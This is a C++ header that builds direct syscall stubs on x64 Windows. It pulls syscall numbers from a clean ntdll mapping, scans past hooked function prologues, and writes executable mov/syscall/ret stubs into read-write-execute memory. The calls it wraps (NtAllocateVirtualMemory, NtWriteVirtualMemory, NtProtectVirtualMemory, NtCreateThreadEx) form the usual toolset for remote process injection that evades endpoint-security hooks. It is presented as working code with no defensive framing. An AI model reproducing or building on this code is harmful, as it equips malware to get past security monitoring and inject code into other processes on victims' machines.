#pragma once
#include <cstdint>

#define WIN32_LEAN_AND_MEAN
#include <Windows.h>
#include <winternl.h>

// Direct syscall stubs for x64 Windows.
// Syscall numbers are resolved at runtime from a clean ntdll mapping
// to support all Windows 10/11 builds.

namespace Syscall
{
    // Syscall numbers — resolved at runtime by Init()
    inline uint32_t ssn_NtAllocateVirtualMemory  = 0;
    inline uint32_t ssn_NtWriteVirtualMemory      = 0;
    inline uint32_t ssn_NtProtectVirtualMemory     = 0;
    inline uint32_t ssn_NtCreateThreadEx           = 0;
    inline uint32_t ssn_NtFreeVirtualMemory        = 0;
    inline uint32_t ssn_NtReadVirtualMemory        = 0;
    inline uint32_t ssn_NtResumeThread             = 0;
    inline uint32_t ssn_NtWaitForSingleObject      = 0;
    inline uint32_t ssn_NtClose                    = 0;
    inline uint32_t ssn_NtOpenProcess              = 0;
    inline uint32_t ssn_NtQueryInformationProcess  = 0;

    inline bool g_Initialized = false;

    // Extract syscall number from the first bytes of an Nt* function.
    // Pattern: 4C 8B D1 (mov r10, rcx) B8 XX XX 00 00 (mov eax, SSN)
    inline uint32_t ExtractSSN(const uint8_t* funcAddr)
    {
        if (!funcAddr) return 0;

        // Standard pattern: mov r10, rcx; mov eax, <ssn>
        if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1 &&
            funcAddr[3] == 0xB8)
        {
            return *reinterpret_cast<const uint32_t*>(funcAddr + 4);
        }

        // Hooked pattern — look for jmp at [0], search nearby for the real stub
        // If the function starts with a jmp (E9 or FF 25), it's hooked.
        // We can still find the SSN by scanning forward.
        // Some hooks preserve the mov r10,rcx; mov eax,SSN before the jmp.
        for (int i = 0; i < 32; i++)
        {
            if (funcAddr[i] == 0x4C && funcAddr[i + 1] == 0x8B && funcAddr[i + 2] == 0xD1 &&
                funcAddr[i + 3] == 0xB8)
            {
                return *reinterpret_cast<const uint32_t*>(funcAddr + i + 4);
            }
        }

        return 0;
    }

    // Resolve a function address from a manually mapped ntdll image
    inline const uint8_t* ResolveExport(const uint8_t* ntdllBase, const char* funcName)
    {
        auto dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(ntdllBase);
        auto nt  = reinterpret_cast<const IMAGE_NT_HEADERS*>(ntdllBase + dos->e_lfanew);
        auto exp = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];

        if (!exp->VirtualAddress) return nullptr;

        auto expDir    = reinterpret_cast<const IMAGE_EXPORT_DIRECTORY*>(ntdllBase + exp->VirtualAddress);
        auto names     = reinterpret_cast<const uint32_t*>(ntdllBase + expDir->AddressOfNames);
        auto ordinals  = reinterpret_cast<const uint16_t*>(ntdllBase + expDir->AddressOfNameOrdinals);
        auto functions = reinterpret_cast<const uint32_t*>(ntdllBase + expDir->AddressOfFunctions);

        for (uint32_t i = 0; i < expDir->NumberOfNames; i++)
        {
            auto name = reinterpret_cast<const char*>(ntdllBase + names[i]);
            if (strcmp(name, funcName) == 0)
            {
                return ntdllBase + functions[ordinals[i]];
            }
        }
        return nullptr;
    }

    // Initialize SSNs from a clean ntdll base (mapped from disk)
    inline bool Init(const uint8_t* cleanNtdll)
    {
        if (!cleanNtdll) return false;

        #define RESOLVE_SSN(name) \
            ssn_##name = ExtractSSN(ResolveExport(cleanNtdll, #name)); \
            if (ssn_##name == 0) { std::printf("[Syscall] Failed to resolve " #name "\n"); return false; }

        RESOLVE_SSN(NtAllocateVirtualMemory);
        RESOLVE_SSN(NtWriteVirtualMemory);
        RESOLVE_SSN(NtProtectVirtualMemory);
        RESOLVE_SSN(NtCreateThreadEx);
        RESOLVE_SSN(NtFreeVirtualMemory);
        RESOLVE_SSN(NtReadVirtualMemory);
        RESOLVE_SSN(NtResumeThread);
        RESOLVE_SSN(NtWaitForSingleObject);
        RESOLVE_SSN(NtClose);
        RESOLVE_SSN(NtOpenProcess);
        RESOLVE_SSN(NtQueryInformationProcess);

        #undef RESOLVE_SSN

        g_Initialized = true;
        return true;
    }

    // ── Inline asm syscall wrappers (MSVC x64 doesn't support inline asm) ──
    // We use a generic DoSyscall trampoline compiled as a .asm file,
    // or we can use a C-callable stub via shellcode.
    //
    // For MSVC x64 we use a small shellcode approach:
    // The stub: mov r10, rcx; mov eax, <ssn>; syscall; ret
    // We write this into executable memory and call it.

    inline uint8_t* g_SyscallStub = nullptr;

    inline bool AllocateStub()
    {
        g_SyscallStub = static_cast<uint8_t*>(
            VirtualAlloc(nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE));
        return g_SyscallStub != nullptr;
    }

    // Build a callable stub for a given SSN at offset in the stub page.
    // Returns a function pointer. Each stub is 16 bytes.
    // Stub: mov r10, rcx (3B) | mov eax, imm32 (5B) | syscall (2B) | ret (1B) = 11 bytes, pad to 16
    inline void* BuildStub(uint32_t ssn, int index)
    {
        uint8_t* p = g_SyscallStub + (index * 16);
        p[0] = 0x4C; p[1] = 0x8B; p[2] = 0xD1;           // mov r10, rcx
        p[3] = 0xB8;                                        // mov eax, imm32
        *reinterpret_cast<uint32_t*>(p + 4) = ssn;
        p[8] = 0x0F; p[9] = 0x05;                           // syscall
        p[10] = 0xC3;                                        // ret
        return p;
    }

    // Typed function pointers
    using NtAllocateVirtualMemory_t = NTSTATUS(NTAPI*)(
        HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,
        PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect);

    using NtWriteVirtualMemory_t = NTSTATUS(NTAPI*)(
        HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
        SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten);

    using NtProtectVirtualMemory_t = NTSTATUS(NTAPI*)(
        HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize,
        ULONG NewProtect, PULONG OldProtect);

    using NtCreateThreadEx_t = NTSTATUS(NTAPI*)(
        PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess, PVOID ObjectAttributes,
        HANDLE ProcessHandle, PVOID StartRoutine, PVOID Argument,
        ULONG CreateFlags, SIZE_T ZeroBits, SIZE_T StackSize,
        SIZE_T MaximumStackSize, PVOID AttributeList);

    using NtFreeVirtualMemory_t = NTSTATUS(NTAPI*)(
        HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize, ULONG FreeType);

    using NtReadVirtualMemory_t = NTSTATUS(NTAPI*)(
        HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
        SIZE_T NumberOfBytesToRead, PSIZE_T NumberOfBytesRead);

    using NtResumeThread_t = NTSTATUS(NTAPI*)(
        HANDLE ThreadHandle, PULONG PreviousSuspendCount);

    using NtWaitForSingleObject_t = NTSTATUS(NTAPI*)(
        HANDLE Handle, BOOLEAN Alertable, PLARGE_INTEGER Timeout);

    using NtClose_t = NTSTATUS(NTAPI*)(HANDLE Handle);

    // Resolved stubs — call these like normal function pointers
    inline NtAllocateVirtualMemory_t  pNtAllocateVirtualMemory  = nullptr;
    inline NtWriteVirtualMemory_t     pNtWriteVirtualMemory     = nullptr;
    inline NtProtectVirtualMemory_t   pNtProtectVirtualMemory   = nullptr;
    inline NtCreateThreadEx_t         pNtCreateThreadEx         = nullptr;
    inline NtFreeVirtualMemory_t      pNtFreeVirtualMemory      = nullptr;
    inline NtReadVirtualMemory_t      pNtReadVirtualMemory      = nullptr;
    inline NtResumeThread_t           pNtResumeThread           = nullptr;
    inline NtWaitForSingleObject_t    pNtWaitForSingleObject    = nullptr;
    inline NtClose_t                  pNtClose                  = nullptr;

    // Build all stubs after Init()
    inline bool BuildAllStubs()
    {
        if (!g_Initialized) return false;
        if (!AllocateStub()) return false;

        int idx = 0;
        pNtAllocateVirtualMemory  = reinterpret_cast<NtAllocateVirtualMemory_t>(BuildStub(ssn_NtAllocateVirtualMemory, idx++));
        pNtWriteVirtualMemory     = reinterpret_cast<NtWriteVirtualMemory_t>(BuildStub(ssn_NtWriteVirtualMemory, idx++));
        pNtProtectVirtualMemory   = reinterpret_cast<NtProtectVirtualMemory_t>(BuildStub(ssn_NtProtectVirtualMemory, idx++));
        pNtCreateThreadEx         = reinterpret_cast<NtCreateThreadEx_t>(BuildStub(ssn_NtCreateThreadEx, idx++));
        pNtFreeVirtualMemory      = reinterpret_cast<NtFreeVirtualMemory_t>(BuildStub(ssn_NtFreeVirtualMemory, idx++));
        pNtReadVirtualMemory      = reinterpret_cast<NtReadVirtualMemory_t>(BuildStub(ssn_NtReadVirtualMemory, idx++));
        pNtResumeThread           = reinterpret_cast<NtResumeThread_t>(BuildStub(ssn_NtResumeThread, idx++));
        pNtWaitForSingleObject    = reinterpret_cast<NtWaitForSingleObject_t>(BuildStub(ssn_NtWaitForSingleObject, idx++));
        pNtClose                  = reinterpret_cast<NtClose_t>(BuildStub(ssn_NtClose, idx++));

        return true;
    }
}
